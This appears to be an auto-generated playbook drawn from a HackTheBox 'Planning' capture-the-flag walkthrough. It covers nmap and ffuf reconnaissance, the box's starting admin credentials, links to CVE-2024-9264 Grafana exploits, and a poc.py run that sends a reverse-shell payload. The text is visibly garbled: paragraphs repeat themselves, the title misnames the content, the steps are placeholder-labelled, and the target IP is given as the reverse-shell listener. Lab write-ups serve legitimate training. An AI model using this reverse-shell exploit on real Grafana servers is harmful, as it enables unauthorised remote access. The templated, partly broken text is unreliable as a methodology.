# Port scan

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B926B813787043D`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Planning/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Planning/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** CTF 11
**Difficulty:** 

## Description

This is a very simple machine, and each step is easy to see and think of. There is even a direct exploit script to get a shell in one click. This is a very simple machine, and each step is easy to see and think of. There is even a direct exploit script to get a shell in one click.

## Concept

This is a very simple machine, and each step is easy to see and think of. There is even a direct exploit script to get a shell in one click. This is a very simple machine, and each step is easy to see and think of. There is even a direct exploit script to get a shell in one click.

## Objective

Reproduce the documented solution for Port scan and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, ffuf, dirb, curl, netcat, python, file, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sC -sV -Pn {target_ip} -oN ./nmap.txt

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 62:ff:f6:d4:57:88:05:ad:f4:d3:de:5b:9b:f8:50:f1 (ECDSA)
|_  256 4c:ce:7d:5c:fb:2d:a0:9e:9f:bd:f5:5c:5e:61:50:8a (ED25519)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Edukate - Online Education Website
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
ffuf -u http://planning.htb/FUZZ -w /usr/share/wordlists/dirb/common.txt

                        [Status: 200, Size: 23914, Words: 8236, Lines: 421, Duration: 373ms]
css                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 358ms]
img                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 343ms]
index.php               [Status: 200, Size: 23914, Words: 8236, Lines: 421, Duration: 452ms]
js                      [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 342ms]
lib                     [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 359ms]
:: Progress: [4614/4614] :: Job [1/1] :: 82 req/sec :: Duration: [0:00:54] :: Errors: 0 ::
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
ffuf -u http://planning.htb/ -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host:FUZZ.planning.htb" -fs 178

grafana                 [Status: 302, Size: 29, Words: 2, Lines: 3, Duration: 98ms]
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** Machine Information

As is common in real life pentests, you will start the Planning box with credentials for the following account: admin / 0D5oT70Fq13EvB5r

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
https://github.com/z3k0sec/CVE-2024-9264-RCE-Exploit
CVE-2024-9264-RCE-Exploit in Grafana via SQL Expressions

https://github.com/nollium/CVE-2024-9264
Grafana Post-Auth DuckDB SQL Injection (RCE, File Read)

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** ┌──(wither㉿localhost)-[~/Templates/htb-labs/Planning/CVE-2024-9264-RCE-Exploit]
└─$ python3 poc.py -h                                                                             
usage: poc.py [-h] --url URL --username USERNAME --password PASSWORD --reverse-ip REVERSE_IP --reverse-port REVERSE_PORT

Authenticate to Grafana and create a reverse shell payload

options:
  -h, --help            show this help message and exit
  --url URL             Grafana URL (e.g., http://127.0.0.1:3000)
  --username USERNAME   Grafana username
  --password PASSWORD   Grafana password
  --reverse-ip REVERSE_IP
                        Reverse shell IP address
  --reverse-port REVERSE_PORT
                        Reverse shell port

┌──(wither㉿localhost)-[~/Templates/htb-labs/Planning/CVE-2024-9264-RCE-Exploit]
└─$ python3 poc.py --url http://grafana.planning.htb --username admin --password 0D5oT70Fq13EvB5r --reverse-ip {target_ip} --reverse-port 443
[SUCCESS] Login successful!
Reverse shell payload sent successfully!
Set up a netcat listener on 443

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Planning/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Planning/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
